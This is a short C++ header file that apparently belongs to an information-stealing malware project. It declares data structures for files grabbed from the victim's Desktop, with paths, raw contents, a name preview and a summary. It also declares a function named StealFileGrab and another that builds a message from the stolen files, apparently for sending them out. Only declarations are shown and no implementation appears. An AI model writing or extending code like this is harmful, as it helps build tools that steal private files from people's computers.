#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct FileGrabFile {
    std::string rel;  // "Files/Desktop/<file>"
    std::vector<uint8_t> data;
};

struct FileGrabOut {
    bool found = false;
    long nfiles = 0;
    uint64_t nbytes = 0;
    std::vector<std::string> names;  // preview (max ~24)
    std::vector<FileGrabFile> files;
    std::string summary;
};

FileGrabOut StealFileGrab();
std::string BuildFileGrabMsg(const FileGrabOut& f);
